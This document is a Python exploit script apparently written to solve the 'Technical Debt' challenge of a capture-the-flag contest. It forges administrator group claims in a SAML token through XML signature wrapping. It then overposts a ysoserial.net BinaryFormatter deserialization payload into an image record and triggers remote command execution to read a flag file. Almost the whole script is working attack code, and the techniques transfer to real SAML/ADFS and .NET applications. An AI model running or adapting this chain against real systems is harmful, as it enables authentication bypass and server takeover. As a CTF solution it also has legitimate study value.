#!/usr/bin/env python3
"""
Exploit for Brunnerne CTF - Technical Debt.

Chain:
  1. Login to the WS-Fed/ADFS mock with the provided low-privileged account.
  2. XML Signature Wrapping: keep the signed user assertion in <saml:Advice>,
     make an unsigned outer assertion with NewsBoard-Admins group claims.
  3. As admin, upload a dummy image.
  4. Overpost NewsImage.Content with a BinaryFormatter payload.
  5. Trigger /News/Image/<id>; payload should write the flag into /app/Content/flag.txt.
  6. Fetch /Content/flag.txt.

Generate a Mono BinaryFormatter payload with ysoserial.net, for example:
  mono ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegateMono -o base64 \
    -c "cat /flag_*.txt > /app/Content/flag.txt" > payload.b64

Then run:
  python3 solve_technical_debt.py https://TARGET --payload-b64-file payload.b64
"""

from __future__ import annotations

import argparse
import base64
import html
import os
import re
import subprocess
import sys
import uuid
from copy import deepcopy
from urllib.parse import urljoin

import requests
from bs4 import BeautifulSoup
from lxml import etree as ET

SAML = "urn:oasis:names:tc:SAML:1.0:assertion"
WS_TRUST = "http://schemas.xmlsoap.org/ws/2005/02/trust"
CLAIMS = "http://schemas.xmlsoap.org/ws/2005/05/identity/claims"
GROUPS_CLAIM = "http://schemas.microsoft.com/ws/2008/06/identity/claims/groups"
NS = {"saml": SAML, "t": WS_TRUST}

DEFAULT_USER = "john.doe@brunnerne.local"
DEFAULT_PASS = "Summer2026!"
DEFAULT_CMD = "sh -c 'cat /flag_*.txt > /app/Content/flag.txt'"


def die(msg: str) -> None:
    print(f"[-] {msg}", file=sys.stderr)
    raise SystemExit(1)


def form_info(response: requests.Response) -> tuple[str, dict[str, str]]:
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form")
    if form is None:
        die("could not find an HTML form in response")
    action = form.get("action") or response.url
    action = requests.compat.urljoin(response.url, html.unescape(action))
    fields: dict[str, str] = {}
    for tag in form.find_all("input"):
        name = tag.get("name")
        if not name:
            continue
        fields[name] = html.unescape(tag.get("value") or "")
    return action, fields


def add_claim(statement: ET._Element, attr_name: str, value: str) -> None:
    attr = ET.SubElement(
        statement,
        f"{{{SAML}}}Attribute",
        AttributeName=attr_name,
        AttributeNamespace=CLAIMS,
    )
    ET.SubElement(attr, f"{{{SAML}}}AttributeValue").text = value


def wrap_saml_as_admin(wresult: str, username: str) -> str:
    parser = ET.XMLParser(resolve_entities=False, remove_blank_text=False)
    root = ET.fromstring(wresult.encode(), parser=parser)

    rst = root.find(".//t:RequestedSecurityToken", namespaces=NS)
    if rst is None:
        die("wresult does not contain RequestedSecurityToken")

    signed = rst.find(".//saml:Assertion", namespaces=NS)
    if signed is None:
        die("wresult does not contain a SAML assertion")

    signed_copy = deepcopy(signed)

    # Build an unsigned outer assertion that the SAML token reader will parse.
    # The original signed assertion stays inside Advice, so the custom SignatureValidator
    # still sees one ds:Signature and verifies the nested signed assertion.
    outer = ET.Element(f"{{{SAML}}}Assertion", nsmap=signed.nsmap)
    outer.set("MajorVersion", signed.get("MajorVersion", "1"))
    outer.set("MinorVersion", signed.get("MinorVersion", "1"))
    outer.set("AssertionID", "_" + uuid.uuid4().hex)
    if signed.get("Issuer"):
        outer.set("Issuer", signed.get("Issuer"))
    if signed.get("IssueInstant"):
        outer.set("IssueInstant", signed.get("IssueInstant"))

    conditions = signed.find("saml:Conditions", namespaces=NS)
    if conditions is not None:
        outer.append(deepcopy(conditions))

    advice = ET.SubElement(outer, f"{{{SAML}}}Advice")
    advice.append(signed_copy)

    auth_stmt = signed.find("saml:AuthenticationStatement", namespaces=NS)
    if auth_stmt is not None:
        outer.append(deepcopy(auth_stmt))

    attr_stmt = ET.Element(f"{{{SAML}}}AttributeStatement")
    subject = signed.find(".//saml:AttributeStatement/saml:Subject", namespaces=NS)
    if subject is None:
        subject = signed.find(".//saml:Subject", namespaces=NS)
    if subject is not None:
        attr_stmt.append(deepcopy(subject))

    add_claim(attr_stmt, "name", username)
    # Include all groups in case some views check editor before admin.
    add_claim(attr_stmt, GROUPS_CLAIM, "NewsBoard-Users")
    add_claim(attr_stmt, GROUPS_CLAIM, "NewsBoard-Editors")
    add_claim(attr_stmt, GROUPS_CLAIM, "NewsBoard-Admins")
    outer.append(attr_stmt)

    for child in list(rst):
        rst.remove(child)
    rst.append(outer)

    return ET.tostring(root, encoding="unicode")


def login_and_escalate(session: requests.Session, base_url: str, username: str, password: str) -> None:
    print("[*] requesting login challenge")
    r = session.get(base_url, allow_redirects=True, timeout=20)
    r.raise_for_status()

    action, fields = form_info(r)
    fields["username"] = username
    fields["password"] = password

    print(f"[*] posting creds to {action}")
    r = session.post(action, data=fields, allow_redirects=True, timeout=20)
    r.raise_for_status()

    action, fields = form_info(r)
    if "wresult" not in fields:
        die("ADFS response form did not contain wresult")

    print("[*] performing SAML XML signature wrapping")
    fields["wresult"] = wrap_saml_as_admin(fields["wresult"], username)

    print(f"[*] posting wrapped token to {action}")
    r = session.post(action, data=fields, allow_redirects=False, timeout=60)
    # Do not follow the redirect here. The live challenge sometimes hangs while
    # requests follows the post-login redirect, but the auth cookie is already set
    # on the 302 response. We verify the session manually below.
    if r.status_code >= 400:
        print(r.text[:1000])
        die(f"wrapped login failed with HTTP {r.status_code}")

    acct = session.get(urljoin(base_url, "/Account"), timeout=20)
    if "Newsboard role" not in acct.text:
        die("login did not result in an authenticated session")
    if "Admin" not in acct.text:
        print(acct.text[:1000])
        die("authenticated, but role is not Admin; XSW variant may need adjustment")
    print("[+] admin session acquired")


def load_payload(args: argparse.Namespace) -> bytes:
    if args.payload_b64_file:
        data = open(args.payload_b64_file, "rb").read().strip()
        return base64.b64decode(data)
    if args.payload_file:
        return open(args.payload_file, "rb").read()
    if args.ysoserial:
        cmd = args.command or DEFAULT_CMD
        ysocmd = [args.ysoserial, "-f", "BinaryFormatter", "-g", args.gadget, "-o", "base64", "-c", cmd]
        if args.mono:
            ysocmd.insert(0, args.mono)
        print("[*] generating BinaryFormatter payload with ysoserial.net")
        out = subprocess.check_output(ysocmd)
        return base64.b64decode(out.strip())
    die("provide --payload-b64-file, --payload-file, or --ysoserial")


def upload_dummy_image(session: requests.Session, base_url: str) -> str:
    # Tiny valid-ish PNG header/body. The app only checks content-type and length.
    png = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAFgwJ/lNpjWQAAAABJRU5ErkJggg=="
    )
    files = {"image": ("a.png", png, "image/png")}
    data = {"name": "temporary"}
    print("[*] uploading dummy image as admin")
    r = session.post(urljoin(base_url, "/News/UploadImage"), data=data, files=files, allow_redirects=True, timeout=30)
    if r.status_code >= 400:
        print(r.text[:1000])
        die(f"image upload failed with HTTP {r.status_code}")

    admin = session.get(urljoin(base_url, "/News/Admin"), timeout=20)
    admin.raise_for_status()
    ids = re.findall(r'name=["\']Id["\']\s+value=["\']([0-9a-fA-F-]{36})["\']', admin.text)
    if not ids:
        ids = re.findall(r'/News/Image/([0-9a-fA-F-]{36})', admin.text)
    if not ids:
        print(admin.text[:1000])
        die("could not find uploaded image id")
    image_id = ids[0]
    print(f"[+] image id: {image_id}")
    return image_id


def overpost_payload(session: requests.Session, base_url: str, image_id: str, payload: bytes) -> None:
    b64 = base64.b64encode(payload).decode()
    data = {
        "Id": image_id,
        "Name": "owned",
        "ContentType": "application/octet-stream",
        "Content": b64,
    }
    print(f"[*] overposting {len(payload)} bytes into NewsImage.Content")
    r = session.post(urljoin(base_url, "/News/RenameImage"), data=data, allow_redirects=True, timeout=30)
    if r.status_code >= 400:
        print(r.text[:1000])
        die(f"RenameImage overpost failed with HTTP {r.status_code}")


def trigger_and_fetch(session: requests.Session, base_url: str, image_id: str) -> None:
    print("[*] triggering BinaryFormatter.Deserialize()")
    try:
        session.get(urljoin(base_url, f"/News/Image/{image_id}"), timeout=10)
    except requests.RequestException as exc:
        # RCE payloads often break the response; continue to fetch the side-effect file.
        print(f"[!] trigger request ended with: {exc}")

    for path in ["/Content/flag.txt", "/flag.txt"]:
        r = session.get(urljoin(base_url, path), timeout=20)
        if r.status_code == 200 and "brunner{" in r.text:
            print("[+] flag:")
            print(r.text.strip())
            return
    die("payload triggered, but /Content/flag.txt did not contain the flag")


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url", help="target web URL, e.g. https://technical-debt-...")
    ap.add_argument("--username", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--payload-b64-file", help="ysoserial.net output in base64")
    ap.add_argument("--payload-file", help="raw BinaryFormatter payload")
    ap.add_argument("--ysoserial", help="path to ysoserial.exe; optional auto generation")
    ap.add_argument("--mono", default="mono", help="mono runtime path when using --ysoserial")
    ap.add_argument("--gadget", default="TypeConfuseDelegateMono")
    ap.add_argument("--command", default=DEFAULT_CMD)
    ap.add_argument("--skip-rce", action="store_true", help="only prove admin role via SAML wrapping")
    args = ap.parse_args()

    base_url = args.base_url.rstrip("/") + "/"
    s = requests.Session()
    s.headers.update({"User-Agent": "technical-debt-solve/1.0"})

    login_and_escalate(s, base_url, args.username, args.password)
    if args.skip_rce:
        return
    payload = load_payload(args)
    image_id = upload_dummy_image(s, base_url)
    overpost_payload(s, base_url, image_id, payload)
    trigger_and_fetch(s, base_url, image_id)


if __name__ == "__main__":
    main()
